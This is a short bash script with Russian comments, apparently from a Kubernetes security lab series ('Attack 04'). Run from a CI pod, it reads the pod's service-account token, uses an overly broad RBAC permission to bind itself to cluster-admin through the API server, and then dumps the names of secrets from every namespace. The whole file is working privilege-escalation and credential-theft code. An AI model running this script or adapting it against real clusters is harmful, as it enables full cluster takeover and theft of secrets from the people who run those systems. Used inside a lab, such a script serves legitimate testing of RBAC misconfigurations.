#!/usr/bin/env bash
# Атака 04: из пода CI с токеном ci-runner повышаем себя до cluster-admin
# через создание ClusterRoleBinding (разрешено ошибочным RBAC), затем читаем
# секреты всего кластера.
set -uo pipefail
NS=lab; POD=ci-runner

kubectl -n $NS exec $POD -- sh -c '
  SA=/var/run/secrets/kubernetes.io/serviceaccount
  TOKEN=$(cat $SA/token)
  API=https://$KUBERNETES_SERVICE_HOST
  H="Authorization: Bearer $TOKEN"

  echo "== 1. До эскалации: читаем секреты всех неймспейсов"
  curl -sk -m10 -o /dev/null -w "HTTP %{http_code}\n" -H "$H" $API/api/v1/secrets

  echo "== 2. Создаём ClusterRoleBinding на cluster-admin для самих себя"
  curl -sk -m10 -X POST -H "$H" -H "Content-Type: application/json" \
    $API/apis/rbac.authorization.k8s.io/v1/clusterrolebindings -d "{
      \"apiVersion\":\"rbac.authorization.k8s.io/v1\",\"kind\":\"ClusterRoleBinding\",
      \"metadata\":{\"name\":\"ci-runner-pwn\"},
      \"subjects\":[{\"kind\":\"ServiceAccount\",\"name\":\"ci-runner\",\"namespace\":\"lab\"}],
      \"roleRef\":{\"apiGroup\":\"rbac.authorization.k8s.io\",\"kind\":\"ClusterRole\",\"name\":\"cluster-admin\"}}" \
    | grep -E "\"(kind|name|message|code)\""

  echo "== 3. После эскалации: читаем секреты всех неймспейсов"
  CODE=$(curl -sk -m10 -o /tmp/secrets.json -w "%{http_code}" -H "$H" $API/api/v1/secrets)
  echo "HTTP $CODE"
  echo "секреты всех неймспейсов (первые имена):"
  grep "\"name\":" /tmp/secrets.json | head -4
  if [ "$CODE" = 200 ]; then echo "ATTACK-RESULT: success"; else echo "ATTACK-RESULT: failed"; fi
'
